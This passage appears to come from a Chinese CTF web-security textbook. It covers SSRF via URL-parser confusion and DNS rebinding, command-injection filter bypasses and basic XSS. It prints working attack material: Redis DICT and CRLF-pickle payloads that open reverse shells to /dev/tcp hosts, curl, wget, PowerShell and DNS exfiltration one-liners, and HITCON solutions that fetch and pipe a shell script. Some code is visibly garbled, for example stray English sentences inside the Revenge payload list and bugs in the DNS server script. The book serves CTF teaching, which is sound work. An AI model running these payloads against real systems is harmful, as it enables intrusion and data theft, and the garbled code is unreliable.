        die('url fomat error');
    }
    try{
        $url_parse=parse_url($url);
    }catch(Exception $e){
        die('url fomat error');
        return false;
    }
    $hostname = $url_parse['host'];
    $ip = gethostbyname($hostname);
    $int_ip = ip2long($ip);
    return ip2long('127.0.0.0') >>24 == $int_ip>>24 || ip2long('10.0.0.0') >>24 ==$int_ip>>24 || ip2long('172.16.0.0')>>20 == $int_ip>>20 ||ip2long('192.168.0.0') >>16 == $int_ip>>16;
}
function safe_request_url($url){
    if (check_inner_ip($url)){
        echo $url.' is inner ip';
    }else{
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
        curl_setopt($ch, CURLOPT_HEADER, 0);
        $output = curl_exec($ch);
        $result_info = curl_getinfo($ch);
        if($result_info['redirect_url']){
            safe_request_url($result_info['redirect_url']);
        }
        curl_close($ch);
        var_dump($output);
    }
}
$url = $_GET['url'];
if(!empty($url)){
    safe_request_url($url);
}
?>
```

如果 URL 是 `COPY0@127.0.0.1:80@baidu.com`，那么进入 `safe_request_url`，`parse_url` 获取的 host 是 `baidu.com`，而 `curl` 获取的是 `127.0.0.1:80`，因此 IP 检测是正常的。网站域名和实际 curl 请求被构造为 `127.0.0.1`，从而实现了 SSRF 攻击，获取 flag 的操作如图 2.28 所示。

![](img/506531_1_En_2_Fig28_HTML.png)

图 2.28

获取 flag

除了 PHP，不同语言解析 URL 的方式也不同。更多信息请参考 [`www.blackhat.com/docs/us-17/thursday/us-17-Tsai-A-New-Era-Of-SSRF-Exploiting-URL-Parser.-In-Trending-Programming-Languages.pdf`](https://www.blackhat.com/docs/us-17/thursday/us-17-Tsai-A-New-Era-Of-SSRF-Exploiting-URL-Parser.-In-Trending-Programming-Languages.pdf)。

#### 2.1.4.4 DNS 重绑定

在某些情况下，SSRF 的过滤可能如下：从传入的 URL 中提取主机，然后进行 DNS 解析，获取 IP 地址，检查 IP 地址是否合法，如果通过，则再次发起 curl 请求。如果第一次请求的 DNS 解析返回正常地址，而第二次请求的 DNS 解析返回恶意地址，那么 DNS 重绑定攻击就完成了。

DNS 重绑定攻击首先要求攻击者拥有自己的域名，通常有两种方式。第一种是绑定两条记录，见图 2.29，其中解析是随机的但不一定是交替的。因此，这种方法需要一定的成功概率。

![](img/506531_1_En_2_Fig29_HTML.png)

图 2.29

两条记录

第二种方法更稳定，你可以搭建自己的 DNS 服务器并在其上运行自己的解析服务，使其每次返回不同的结果。

为域名添加两条解析，一条 A 记录指向服务器地址，一条 NS 记录指向前一条记录的地址。

DNS 服务器代码如下：

```python
from twisted.internet import reactor, defer
from twisted.names import client, dns, error, server

record={}
class DynamicResolver(object):
    def _doDynamicResponse(self, query):
        name = query.name.name
        if name not in record or record[name]<1:
            ip="8.8.8.8"
        else:
            ip="127.0.0.1"
        if name not in record:
            record[name]=0
        record[name]+=1
        print name+" ===> "+ip
        answer = dns.RRHeader(name=name,type=dns,cls=dns.IN,ttl=0,payload=dns.Record_A(address=b'%s'%ip,ttl=0))
        answers = [answers]
        authority = []
        additional = []
        return answers, authority, additional
    def query(self, query, timeout=None):
        return defer.succeed(self._doDynamicResponse(query))

def main():
    factory = server.DNSServerFactory(clients = [DynamicResolver(), \
        client.Resolver(resolv='/etc/resolv.conf')])
    protocol = dns.DNSDatagramProtocol(controller=factory)
    reactor.listenUDP(53, protocol)
    reactor.run()

if __name__ == '__main__':
    raise SystemExit(main())
```

请求结果如图 2.30 所示。

![](img/506531_1_En_2_Fig30_HTML.png)

图 2.30

结果

### 2.1.5 CTF 中的 SSRF

1.  第 13 届 CUIT 校赛胖哈勃杯 Web300 短域名工具



WAF 会首次解析域名的 IP 地址，然后判断其是否为内网 IP。若不是，则使用 CURL 请求该域名。这涉及 CURL 第二次请求域名、解析，并向 DNS 服务器重新请求内网 IP，从而绕过限制。实际效果参见第 1.3.4.4 节。

在标题中，请求`http://domain/tools.php?a=s&u=http://ip:88/_testok`等同于`http://127.0.0.1/tools.php?a=s&u=http://ip:88/_testok`；同时，可以从`phpinfo`中收集大量有用信息，例如 Redis 的主机地址，如图 2.31 所示。

![](img/506531_1_En_2_Fig31_HTML.png)

图 2.31

phpinfo

此外，`libcurl`是较旧的 7.19.7 版本，仅支持 TFTP、FTP、Telnet、DICT、HTTP 和 FILE 协议，通常使用 Gopher 协议攻击 Redis，但也可使用 DICT 协议攻击 Redis。

```
54.223.247.98:2222/tools.php?a=s&u=dict://www.x.cn:6379/config:set:dir:/var/spool/cron/
54.223.247.98:2222/tools.php?a=s&u=dict://www.x.cn:6379/config:set:dbfilename:root
54.223.247.98:2222/tools.php?a=s&u=dict://www.x.cn:6379/set:0:"\x0a\x0a*/1\cr x20*\x20*\x20*.\x20*\x20/bin/bash\x20-i\x20>\x26\x20/dev/tcp/vps/8888\x200>\x261\x0a\x0a\x0a"
54.223.247.98:2222/tools.php?a=s&u=dict://www.x.cn:6379/save
```

攻击结果如图 2.32 所示。

![](img/506531_1_En_2_Fig32_HTML.png)

图 2.32

获取 flag

1.  2.

    护网杯 2019 easy_python

2019 年护网杯中有一道关于 Redis 的 SSRF 攻击挑战。我们在赛后复现了该题目并以此为例进行分析。

首先，随机登录并找到 flask 的 session 值，登录后向你的 VPS 发起请求作为请求的函数，你将获得如图 2.33 所示的信息。

![](img/506531_1_En_2_Fig33_HTML.png)

图 2.33

获取信息

关键信息是使用了 Python 3 和`urllib`，查看返回包可获得如图 2.34 所示的信息。

![](img/506531_1_En_2_Fig34_HTML.jpg)

图 2.34

响应

看到返回包中的 Nginx，有经验的参赛者会猜测这是由于 Nginx 配置错误导致的目录遍历漏洞，通过`./__pycache__/`获取 pyc 文件。在不知道文件名的情况下，可以遍历常见文件名获取`main.cpython-37.pyc`和`views.cpython-37.pyc`，参见图 2.35。

![](img/506531_1_En_2_Fig35_HTML.png)

图 2.35

遍历常见文件名

然后测试了`request`函数，发现不允许请求本地地址，参见图 2.36。

![](img/506531_1_En_2_Fig36_HTML.png)

图 2.36

不允许本地地址

这里绕过本地过滤很简单，代码不是很严格，使用`0`代表 localhost，参见图 2.37。

![](img/506531_1_En_2_Fig37_HTML.png)

图 2.37

绕过结果

这是我第一次使用 CVE-2019-9740（Python urllib CRLF 注入）攻击 Redis。我们可以通过这个 CRLF 漏洞写入恶意序列化字符串，然后访问页面触发反弹 shell 来写入恶意字符串。序列化字符串代码如下。

```python
import sys
import requests
import pickle
import urllib

class Exploit():
    def __init__(self, host, port):
        self.url = 'http://%s:%s' % (host, port)
        self.req = requests

    def random_str(self):
        import random, string
        return ''.join(random.sample(string.ascii_letters, 10))

    def do_exploit(self):
        self.req.post(self.url + '/login/', data={"username":self.random_str()})
        payload2 = '0:6379?\r\nSET session:34d7439d-d198-4ea9-bcc6-11c0fb7df25a"\x80\cr\cr\x80\cr\nx03cposix\crnsystem\nq\cr\x\x00\x00\x\x00\x00bash -c\cr\"sh -i >\x26 /dev/tcp/172.20.0.3/1234 0>\x261\cr"q\x\x01\x85q\x02Rq\x03."\r\n'
        res = self.req.post(self.url + '/request/', data={'url': "http://" + payload2 + ":2333/?"})
        print(res.content)

if __name__ == "__main__":
    exp = Exploit(sys.argv[1], sys.argv[2])
    exp.do_exploit()
```

通过查看弹出 shell 中的信息，可以看到需要执行提权。参见图 2.38。

![](img/506531_1_En_2_Fig38_HTML.png)

图 2.38

需要执行提权

获得 shell 后，信息收集发现 Redis 是以 root 权限启动的，但写入 SSH 私钥和 webshell 等并不实际，因此考虑利用 Redis 的主从模式（在 WCTF 2019 决赛中，LCBC 战队成员赛后分享，由于一个新的 RCE 漏洞（源于 Redis 主从复制）导致 RCE 读取 flag。

为了应对大量读写的问题，Redis 提供了主从模型，使用一个 Redis 实例作为主机仅用于写入，其他实例作为从机仅用于读取，由于此时已完全控制 Redis，可以通过将此机器设置为你自己 VPS 的从机，并通过 FULLSYNC 同步在主机上备份，从而加载恶意扩展。你可以在 Github 上找到关于此攻击的 exp，例如[`github.com/n0b0dyCN/redis-rogue-server`](https://github.com/n0b0dyCN/redis-rogue-server)。

这里，由于触发点，无法严格运行上述 exp 提供的流程。

首先，在 shell 中设置 VPS 从机，然后将`dbfilename`设置为`exp.so`，并手动执行 exp 中的前两步，如图 2.39 所示。

![](img/506531_1_En_2_Fig39_HTML.png)

图 2.39

执行过程

然后，移除`load module`后的所有函数，并在 VPS 上运行 exp。最后，在 Redis 上手动执行剩余步骤，并使用扩展提供的函数读取 flag，参见图 2.40。

![](img/506531_1_En_2_Fig40_HTML.png)

图 2.40

获取 flag

## 2.2 命令执行漏洞

通常，当开发者使用某些执行命令函数而未对用户输入的数据进行安全检查时，可以注入恶意命令，使整个服务器面临风险。作为 CTFer，命令执行可用于以下目的：(i) 直接获取 flag；(ii) 执行反弹 shell，然后进入内网入口；(iii) 利用出题人对权限和挑战环境控制不严，防止其他队伍解题，从而在时间上获得优势。

在 CTF 中，命令执行通常发生在远程，称为远程命令执行（RCE），或 RCE（远程代码执行）。本节中的所有 RCE 都是远程命令执行。

本节将描述常见的 RCE 漏洞和绕过 WAF 的方法，然后通过一些经典题目让读者了解 CTF 中的 RCE 题目。

### 2.2.1 命令执行原理与测试方法

以下介绍命令注入的基本原理，包括`cmd.exe`和`bash`在解析命令时的问题，不同操作系统中命令执行的异同，以及如何测试 CTF 题目直到最终获取 flag。

#### 2.2.1.1 命令执行原理



在各种编程语言中，各种函数经常执行外部程序以方便程序处理，当这些函数被调用执行命令而未对输入进行过滤时，可能会通过注入恶意命令造成巨大危害。

以下是 PHP 中`system()`函数的一个示例。

```php
<?php
$dir = $_GET['d'];
system("echo " . $dir); // 执行 echo 程序，将参数字符串输出到网页。
?>
```

这段代码的正常功能是调用操作系统的`echo`程序，将从`d`参数接收的字符串作为`echo`程序的输入，最后，`system()`函数将`echo`程序的结果返回到网页，该结果在操作系统上以命令"echo for test"执行。最终页面显示为"for test"。参见图 2.41。

![图 2.41 结果](img/506531_1_En_2_Fig41_HTML.png)

当您将`d`参数更改为"for test %26%26 whoami"时，网页将显示`whoami`程序执行的结果。参见图 2.42。

![图 2.42 结果](img/506531_1_En_2_Fig42_HTML.png)

通常，特殊字符会被 URL 编码以解决 URL 表达式的歧义，而"%26"是"&"的 URL 编码。为什么注入"&&"字符会导致命令注入？还有其他类似的字符吗？

在各种编程语言中，"&&"是 AND 语法的一种表达，通常以以下格式调用。

`(表达式 1) and (表达式 2)`

当表达式两边都为真时返回 true。类似的语法是`or`，通常用"||"表示。注意它们是惰性的；在 AND 语法中，如果第一个表达式的结果为假，则第二个表达式不会被执行，因为它总是假的。类比于`or`语法，如果第一个表达式为真，则第二个表达式不会被执行，因为它总是真的。

因此，命令注入是通过注入改变原始执行意图的特殊字符来执行攻击者指定的命令。

#### 2.2.1.2 命令执行基础

在测试之前，我们需要了解`cmd.exe`和`bash`在解析命令时的规则，以及 Windows 和 Linux 之间的异同。

1.  **转义字符**

系统`cmd.exe`和`bash`可执行命令能够解析许多特殊字符，它们的存在使得 BAT 批处理和 bash 脚本编写更加直接，但如果你想去除特殊字符的特殊含义，就需要对它们进行转义，因此转义字符就是取消字符的特殊含义。Windows 的转义字符是"^"，Linux 的转义字符是"\"，分别参见图 2.43 和 2.44。

![图 2.43 结果](img/506531_1_En_2_Fig43_HTML.png)

![图 2.44 结果](img/506531_1_En_2_Fig44_HTML.png)

2.  **多命令执行**

在命令注入中，通常需要注入多个命令以扩大危害，以下是一些可以构成多命令执行的字符串：Windows 上的`&&`、`||`、`%0a`；Linux 上的`&&`、`||`、`;`、`$()`、`` ` ``、`%0a`、`%0d`。图 2.45 和 2.46 展示了 Windows 和 Linux 下的多命令执行。图 2.45 显示"noexist || echo pwnpwnpwn"。`noexist`程序本身不存在，因此会报错，但通过注入"||"字符，即使前面报错也会执行后面的"echo pwnpwnpwn"命令。

![图 2.45 结果](img/506531_1_En_2_Fig45_HTML.png)

![图 2.46 结果](img/506531_1_En_2_Fig46_HTML.png)

在上面的例子中，"&&"和"||"使用条件执行来执行多个命令，"%0a"和"%0d"是由于换行符而可以执行的新命令。另外，请注意在 Linux 中，双引号包裹的字符串"$()"或"``"中的内容会被作为命令执行，但单引号中的字符串是纯字符串，不会被解析，参见图 2.47。

![图 2.47 结果](img/506531_1_En_2_Fig47_HTML.png)

3.  **注释标记**

与代码注释类似，当正确利用时，命令执行可以使命令后面的其他字符成为注释内容，从而减少程序执行中的错误。

Windows 的注释符号是"::"，在 BAT 批处理脚本中更常用；Linux 的注释符号是"#"，在 bash 脚本中更常用。

#### 2.2.1.3 命令执行基础测试

当面对未知的命令注入时，最好通过各种 Fuzz 来识别命令注入点和黑名单规则。一般的命令格式如下。

`程序名 1 - 程序参数名 1 参数值 1 && 程序 2 - 程序参数名 2 参数值 2`

以`ping -nc 1 www.baidu.com`为例。

*   程序名：`ping`。
*   参数：`-nc`。
*   参数值：`1`和`www.baidu.com`。
*   程序名和参数值之间的字符串：空格字符。
*   整个顺序。

参数值有时很复杂，可能部分可控，被双引号、单引号包裹，需要注入额外的引号进行转义。例如，构建一个 Fuzz 列表。

`&& curl www.vps.com`
`&&`curl www.vps.com``

".com"网站是美国的网站；

然后，通过将 Fuzz 列表插入命令点，您可以检查自己的服务器网络日志以查看是否存在漏洞。

### 2.2.2 命令执行绕过与技巧

本节介绍在 CTF 中应对命令执行挑战的技术，这需要控制许多因素，例如权限控制和挑战的连接。然而，命令执行是粗暴而直接的，通常有巧妙的方法来绕过测试点。

#### 2.2.2.1 缺少空格

在一些代码审计中，空格经常被禁止或过滤为空，下面进行解释。例如，对于以下 PHP 代码。

```php
<?php
$cmd = str_replace(" ", "", $_GET['cmd']);
echo "CMD: " . $cmd . "<br>";
?>
```

当您将`cmd`参数中的空格过滤为空时，命令"echo pwnpwn"会失败。参见图 2.48。

![图 2.48 结果](img/506531_1_En_2_Fig48_HTML.png)

但是，您可以在命令中使用空格以外的字符（URL 编码为"%20"）。例如"%0b"、"%0c"等。

使用 burp suite 进行 Fuzz。参见图 2.49。再次输入"%09"字符，即"echo%09pwnpwnpwn"，您会发现可以绕过空格限制。参见图 2.50。

![图 2.49 使用 burp suite 进行 Fuzz 绕过](img/506531_1_En_2_Fig49_HTML.png)



![](img/506531_1_En_2_Fig50_HTML.png)

图 2.50

绕过结果

这只是处理未知情况的通用方法之一。如果像`%0a`或`%0d`这样的不可见字符被禁用，你也可以通过字符串捕获来获取空格。

1.  在 Windows 下

    例如，以下命令。`%ProgramFiles:~10,1%`因此，上述命令从第十个字符开始获取一个字符串，即一个空格，如图 2.51 所示。![](img/506531_1_En_2_Fig51_HTML.png)

    图 2.51

    结果

2.  在 Linux 下

    在 Linux 中也有绕过空格的方法。`$IFS$9`

    对 bash 有效，对 zsh 和 dash 无效。

    `{cmd,args}`

    读取文件时使用。

    `cat<>flag`

    `$IFS$9`：Linux 有一个 `IFS`（内部字段分隔符）环境变量，它定义了 bash shell 的命令分隔符，通常是空格。注意，当只注入 `$IFS` 时，即执行的命令结果是 `echo$IFSaaa`，你会看到解析的 `$IFSaaa` 变量不存在，因此你需要一个分隔符来避免这种情况，通常使用 `"$9"`。`"$9"` 表示当前系统 shell 进程的第 9 个参数，通常是一个空字符串。也就是说，最终成功执行的命令是 `"echo$IFS$9aaa"`。

    当然，也可以使用 `"${IFS}"` 进行注入，或者在某些平台上，通过将 `IFS` 变量更改为逗号，即 `";IFS=,;"`，参见图 2.52。![](img/506531_1_En_2_Fig52_HTML.png)

    图 2.52

    结果

#### 2.2.2.2 黑名单关键词

在 CTF 竞赛中，你有时可能会遇到被拒绝列表（黑名单）的关键词，例如 `cat`、`flag` 和其他字符串，可以通过以下方式绕过。

1.  使用变量拼接

    Linux：`a=c;b=at;c=he;d=llo;$a$b ${c}${d}`变量 `a` 是 `c`，变量 `b` 是 `at`，最终 `$a$b` 是 `cat`。变量 `c` 是 `he`，变量 `d` 是 `llo`，最终 `${c}${d}` 是 `hello`，因此这里执行的命令是 "cat hello"。

2.  使用通配符

    在通配符中，`"? "` 代表任何字符串，`"*"` 代表任何字符串。`cat /tm?/fl*`（Linux）`type fla*`（Windows）如上所示，黑名单字符串的绕过是通过使用 `cat` 和 `type` 命令结合通配符来实现的。

3.  借用现有字符串

    如果你禁用了 `"? "` 等字符串，你可以从其他文件借用字符串，并使用 `substr()` 函数截取特定字符。绕过执行的结果如图 2.53 所示。![](img/506531_1_En_2_Fig53_HTML.png)

    图 2.53

    结果

#### 2.2.2.3 无回显执行

在 CTF 中，我们经常遇到命令执行结果不显示在网页上的情况。

在开始之前，我们建议搭建一个 VTest 平台 [`​github.​com/​opensec-cn/​vtest`](https://github.com/opensec-cn/vtest) 进行测试。搭建完成后，使用以下测试代码开始测试。

```php
<?phpexec($_GET['cmd']);?>
```

1.  HTTP 通道

    假设你的域名是 [example.​com](http://example.com)，以下是获取当前用户权限的示例。

    在 Windows 下，目前只能通过相对复杂的命令导出数据（如果 Windows 未来支持 Linux 命令，导出数据会更容易）。

    ```
    for /F %x in ('echo hello') do start http://example.com/httplog/%x
    ```

    `echo hello` 的执行结果通过 `for` 命令保存在 `%x` 变量中，然后拼接到 URL 中。

    执行上述命令后，系统默认浏览器将被调用打开并访问指定网站，最终 `echo hello` 命令的结果将在平台上可用，参见图 2.54。![](img/506531_1_En_2_Fig54_HTML.png)

    图 2.54

    结果

    然而，缺点是调用浏览器时浏览器不会关闭，并且在遇到特殊字符或空格时会出现截断问题，因此你可以借用 Powershell 进行额外数据传输。在 Powershell 2.0 中，执行以下命令。

    ```
    for /F %x in ('echo hello') do powershell $a = [System.Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes('%x')); $b = New-ObjectSystem.Net.WebClient;$b.DownloadString('http://example.com/httplog/'+$a);
    ```

    这里 `echo hello` 的结果经过 Base64 编码，然后通过 Web 请求发送。

    在 Linux 下，由于管道等原因，传输数据极其方便，通常使用 `curl`、`wget` 等程序来取出数据。例如。

    ```
    curl example.com/`whoami`wget example.com/$(id|base64)
    ```
    在上面的例子中，我们在多个命令中使用 `` ` `` 和 `$()` 来拼接字符串，最后通过 `curl`、`wget` 等请求，实现数据取出，参见图 2.55。![](img/506531_1_En_2_Fig55_HTML.png)

    图 2.55

    获取 flag

2.  DNS 通道

    我们通常通过 ping 测试 DNS 出站数据，Windows 和 Linux 的参数略有不同。例如，限制 ping 次数在 Windows 中是 `"-n"`，而在 Linux 中是 `"-c"`。为了兼容性，可以使用 `"ping -nc 1 [test.​example.​com](http://test.example.com)"`。

    在 Linux 下。

    ```
    ping -c 1 `whoami`.example.com
    ```
    在 Windows 下，相对复杂，主要使用 `delims` 命令进行分割处理，最后拼接到域名前缀，然后使用 `ping` 程序进行取出。

    *   < 1> 获取计算机名。

        ```
        for /F "delims=\" %i in ('whoami') do ping -n 1 %i.xxx. example.com
        ```

    *   < 2> 获取用户名。

        ```
        for /F "delims=\ tokens=2" %i in ('whoami') do ping -n 1 %i.xxx. example.com
        ```

3.  时间盲注

    当网络不通时，可以通过时间盲注将数据带出，主要借用 `"&&"` 和 `"||"` 的惰性；在 Linux 下可以使用 `sleep` 函数，而在 Windows 下则有一些选项。耗时命令，例如 `ping -n 5 127.0.0.1`。

4.  写入文件，二次返回

    你可以考虑将执行命令的结果写入 Web 目录，然后通过 Web 重新访问该文件以实现检索。例如，通过 `">"` 重定向，将结果导出到 Web 目录 [`​www.​nu1l.​com/​exec/​3.​php?​cmd=​whoami&​gt;test`](http://www.nu1l.com/exec/3.php?cmd=whoami%253etest)，然后再次访问导出的文件 [`​www.​nu1l.​com/​`](http://www.nu1l.com/)。`exec/test` 以获取结果，参见图 2.56。![](img/506531_1_En_2_Fig56_HTML.png)

    图 2.56

    结果

### 2.2.3 现实中的命令执行挑战与解答

在 CTF 竞赛中，很少只测试命令注入挑战，但它们通常与其他更技术性的挑战相结合，例如黑名单绕过、Linux 通配符等。以下是一些经典的挑战。

#### 2.2.3.1 2015 HITCON BabyFirst

PHP 代码如下。

```php
<?phphighlight_file(__FILE__);$dir = 'sandbox/' . $_SERVER['REMOTE_ADDR'];if (!file_exists($dir))mkdir($dir);chdir($dir);$args = $_GET['args'];for ($i=0; $i<count($args); $i++) {if (!preg_match('/^\w+$/', $args[$i]))exit();}exec("/bin/orange " .implode(" ", $args));?>
```

问题是为每个人创建一个沙箱目录，然后使用正则规则 `"^\w+$"` 限制字符串。由于正则 `"/^\w+$/"` 没有启用多行匹配，因此可以使用 `"\n"`（`%0a`）换行符执行其他命令。这允许你单独执行 `touch abc` 命令。




/1.php?args[0]=x%0a&amp;args[1]=touch&amp;args[2]=abc 然后创建一个新文件 1，其内容设置为反弹 shell，其中 192.168.0.9 是 VPS 服务器的 IP，23333 是反弹端口。然后使用 Python 的`pyftpdlib`模块构建一个匿名 FTP 服务，参见图 2.57。![](img/506531_1_En_2_Fig57_HTML.png)

图 2.57

执行过程

最后，使用`busybox`中的`ftp`命令获取文件。

```
busybox ftpget ip 1
```

将 IP 转换为十进制，即 192.168.0.9 的十进制为 3232235529，可以通过 ping 它来验证最终请求的 IP 是否正确。

转换脚本如下。

```php
<?php
$ip = "192.168.0.9";
$ip = explode('.' , $ip);
$r = ($ip[0] << 24) | ($ip[1] << 16) | ($ip[2] << 8) | $ip[3];
if ($r < 0) {
    $r += 4294967296;
}
echo $r;
?>
```

服务器监听端口，如图 2.58 所示。![](img/506531_1_En_2_Fig58_HTML.png)

图 2.58

服务器监听端口

最终整个解决过程如下。使用 FTP 下载反弹 shell 脚本。

```
/1.php?args[0]=x%0a&amp;args[1]=busybox&amp;args[2]=ftpget&amp;args[3]=3232235529&amp;args[4]=1
```

然后执行 shell 脚本。

```
/1.php?args[0]=x%0a&amp;args[1]=bash&amp;args[2]=1
```

#### 2.2.3.2 2017 HITCON BabyFirst Revenge

PHP 代码如下。

```php
<?php
$sandbox = '/www/sandbox/'.md5("orange". $_SERVER['REMOTE_ADDR']);
@mkdir($sandbox);
@chdir($sandbox);
if (isset($_GET['cmd']) && strlen($_GET['cmd']) <= 5) {
    @exec($_GET['cmd']);
} else if (isset($_GET['reset'])) {
    @exec('/bin/rm -rf'. $sandbox);
}
highlight_file(__FILE__);
```

上述代码中最关键的限制是命令长度限制。`strlen($_GET['cmd']) <= 5`意味着每次执行的命令长度只能为 5 或更少。

解决方案是按时间对文件名排序，然后使用"ls -t"将它们拼接在一起。当然，在拼接过程中，你可以使用字符串"\\"的以下行来分隔 touch 程序，参见图 2.59。![](img/506531_1_En_2_Fig59_HTML.png)

图 2.59

执行过程

最终，整个解题过程如下：将`ls -t>g`写入`_`文件；写入 payload；执行`_`生成`g`文件，最后执行`g`文件反弹 shell。使用以下脚本。

```python
import requests
from time import sleep
from urllib import quote

payload = [
    # 生成 `ls -t>g` 文件
    '>ls\cr',
    'ls>_',
    'The "> \cr\cr\',
    '>-t\cr\',
    '>>g',
    'ls>>_',
    # 生成 `curl 192.168.0.9|sh`
    '>sh',
    'The >ba\cr\',
    'The following is a summary of the information provided by the company,>9\cr\',
    'The >0.\cr\',
    '>8\. \cr\cr',
    '>16\cr\',
    '>2\. \cr\cr',
    '>19\cr\',
    'The "> \cr\cr\',
    '>rl\cr',
    'The >cu\cr\cr',
    # 执行
    'sh _',
    'sh g',
]

for i in payload:
    assert len(i) <= 5
    r = requests.get('http://127.0.0.1:20081/2.php?cmd=' + quote(i))
    print i
    sleep(2)
```

生成的`g`文件内容如图 2.60 所示。![](img/506531_1_En_2_Fig60_HTML.png)

图 2.60

(**a**) 和 (**b**) 执行过程

#### 2.2.3.3 2017 HITCON BabyFirst Revenge v2

PHP 代码如下。

```php
<?php
$sandbox = '/www/sandbox/'.md5("orange". $_SERVER['REMOTE_ADDR']);
@mkdir($sandbox);
@chdir($sandbox);
if (isset($_GET['cmd']) && strlen($_GET['cmd']) <= 4) {
    @exec($_GET['cmd']);
} else if (isset($_GET['reset'])) {
    @exec('/bin/rm -rf'. $sandbox);
}
highlight_file(__FILE__);
```

这是之前 BabyFirst Revenge 的更新版本，将命令长度限制为小于或等于 4。`ls>>_`无法使用。

在 Linux 下，"*"的执行类似于"$(dir *)"，即`dir`文件名作为命令执行。

```
##### 生成 "g> ht- sl" 到文件 "v"
'>dir',
'>sl',
'>g\>',
'>ht-',
'*>v',
```

`t`的顺序晚于`s`，所以你可以找到`h`并将其添加到`t`之前，以提高该文件名最后命令的优先级。因此，当"*"被执行时，执行的命令是。

```
dir sl g\> ht- > v
```

最终，`v`文件读取。

```
g> ht- sl
```

##### 将文件"v"反转为文件"x"，内容为"ls -th >g"

```
'>rev',
'*v>x',
```

接下来，写入一个`rev`文件，然后使用"*v"命令。由于只有`rev`和`v`文件包含`v`，命令将是"rev v"，然后将`rev v`文件的内容放入`x`文件。

最终，`x`文件的内容是。

```
ls -th >g
```

payload 的写入方式与 v1 解决方案相同。

## 2.3 XSS 的魔力

跨站脚本攻击（XSS）是一种通常在 Web 应用程序中发现的安全漏洞。XSS 攻击使攻击者能够将客户端脚本注入到其他用户查看的网页中。跨站脚本漏洞可能被攻击者用来绕过访问控制，例如同源策略。在 Symantec 记录的所有安全漏洞中，针对网站进行的跨站脚本攻击约占 84%（截至 2007 年）。[1] XSS 的影响范围从轻微的滋扰到重大的安全风险，具体取决于漏洞网站处理的数据的敏感性以及网站所有者网络实施的任何安全缓解措施的性质——维基百科。

如上所述，XSS 攻击是一种代码注入。如今，针对浏览器的攻防从未停止，许多网站已为重要 Cookie 添加了 HTTP Only 属性，这意味着 JavaScript 代码的执行已无法获取用户的登录凭证（换句话说，无法通过 XSS 攻击窃取 Cookie 来登录他人账户）。尽管同源策略限制了 JavaScript 跨域执行的能力，但 XSS 攻击仍可被视为用户浏览器中的代码执行漏洞，可以静默模拟用户操作（包括文件上传请求等）。这类 XSS 挑战在 CTF 竞赛中已出现多次。

### 2.3.1 XSS 类型

1.  反射型/存储型 XSS

根据 XSS 漏洞的触发特性，XSS 大致可分为反射型（或非持久型）XSS 和存储型（或持久型）XSS。反射型 XSS 通常意味着恶意代码未被服务器存储，每次通过 GET/POST 提交恶意代码，然后触发漏洞。存储型 XSS 则相反，恶意代码被服务器存储，访问页面时直接触发（例如在留言板上留言等）。

这是一个简单的反射型 XSS 示例（图 2.61），用户输入在 HTML 上下文中直接输出，没有任何过滤，就像攻击者"注入"了 HTML，这就是为什么 XSS 也被称为 HTML 注入。这样我们就可以将恶意标签和代码注入到网页中，做我们想做的事情，如图 2.62 所示。![](img/506531_1_En_2_Fig61_HTML.png)

图 2.61

一个简单的反射型 XSS 示例

![](img/506531_1_En_2_Fig62_HTML.png)

图 2.62

结果




然而，这样的载荷会被谷歌浏览器等浏览器直接拦截。因为这样的请求（即 GET 参数中的 JavaScript 标签代码直接打印在 HTML 上下文中）被谷歌浏览器的 XSS Auditor 匹配到，然后请求被直接拦截（这也是近年来谷歌浏览器增强保护策略导致的，在此之前很长一段时间里，攻击者可以任意将 XSS 恶意代码注入网页）。换成 Firefox 浏览器，结果如图 2.63 所示。

![](img/506531_1_En_2_Fig63_HTML.png)

图 2.63

结果

当输入数据被拼接到 HTML 上下文中时，有些会输出到一些特殊位置，例如标签属性的值和 JavaScript 变量的值。此时，可以通过闭合标签或闭合语句来转义载荷。

再举一个例子，输入被输出到标签属性的值（见图 2.64）。通过向标签属性注入"on"事件，我们可以执行恶意代码，如图 2.65 所示。在这两种情况下，由于特征明显，在使用谷歌浏览器时会被谷歌浏览器 XSS Auditor 拦截。

![](img/506531_1_En_2_Fig64_HTML.png)

图 2.64

输入被输出到标签属性的值

![](img/506531_1_En_2_Fig65_HTML.png)

图 2.65

结果

第三种情况是输入被输出到 JavaScript 变量（见图 2.66）。此时，可以构造输入来闭合前面文本中的双引号，同时注入恶意代码（见图 2.67）。

![](img/506531_1_En_2_Fig66_HTML.png)

图 2.66

源代码

![](img/506531_1_En_2_Fig67_HTML.png)

图 2.67

结果

可以看到，这次页面的源代码没有变红，这意味着谷歌浏览器没有拦截这个输入，alert 成功执行，如图 2.68 所示。

![](img/506531_1_En_2_Fig68_HTML.png)

图 2.68

结果

前三种是 XSS 中最简单的情况，输入原样输出在网页上，通过精心构造输入，将输入中的恶意数据混入要执行的 JavaScript 代码中。这也是许多漏洞的根本原因，换句话说：代码和数据没有很好地隔离，导致攻击者利用系统的缺陷，构造输入，然后在系统上执行任意代码。

## 2.3.1 DOM XSS

简单来说，DOM XSS 是指页面中的原始 JavaScript 代码执行后，需要添加 DOM 树节点或修改元素，这会引入被污染的变量并导致 XSS，如图 2.69 所示。它的功能是获取`imgurl`参数中的图片链接，然后拼接一个图片标签并显示在网页上，如图 2.70 所示。

![](img/506531_1_En_2_Fig69_HTML.png)

图 2.69

源代码

![](img/506531_1_En_2_Fig70_HTML.png)

图 2.70

结果

输入不会直接打印到网页进行解析，用户可控的变量会在网页中的原始 JavaScript 执行后获取，恶意代码会被拼接并写入网页，然后才会触发，如图 2.71 所示。

![](img/506531_1_En_2_Fig71_HTML.png)

图 2.71

结果

可以看到，恶意代码最终被拼接到"img"标签中并执行。

## 2.3.2 其他情况

判断上传的文件是否能被浏览器解析为 HTML 代码的关键是 HTTP 响应头中的"Content-Type"元素，无论上传的文件在服务器上保存为什么后缀。只要访问上传文件时返回的"Content-type"是"text/html"，就能被浏览器成功解析和执行。同样，Flash 文件的"application/x-shockwave-flash"也可以注入 XSS 代码。

实际上，浏览器默认会将响应解析为 HTML 内容，例如空的和格式错误的"Content-type"。由于浏览器之间的差异，在实际环境中需要更多测试。例如，谷歌浏览器中空的"Content-type"会被视为"text/html"，如图 2.72 所示，也可以 alert，如图 2.73 所示。

![](img/506531_1_En_2_Fig72_HTML.png)

图 2.72

响应

![](img/506531_1_En_2_Fig73_HTML.png)

图 2.73

结果

